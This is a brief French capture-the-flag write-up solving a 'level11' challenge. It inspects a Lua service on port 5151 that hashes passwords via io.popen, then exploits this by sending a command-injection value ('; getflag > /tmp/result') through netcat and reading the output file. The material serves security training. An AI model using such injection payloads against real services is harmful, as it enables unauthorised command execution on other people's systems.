```bash
ls
```

--> On a un file en .lua, on peut voir son code:
```bash
cat level11.lua
```


Il utilise le port `5151` et demande un mot de passe, si c'est le bon, ca passe.
La premiere intuition serait d'utiliser john the ripper comme precedemment afin de dehash le mot de passe ecrit en clair.

Cependant, pour hash, un appel systeme est utilise (io.popen), on va donc beneficier de cette faille:

```bash
nc 127.0.0.1 5151
; getflag > /tmp/result

cat /tmp/result
```

--> On a notre flag !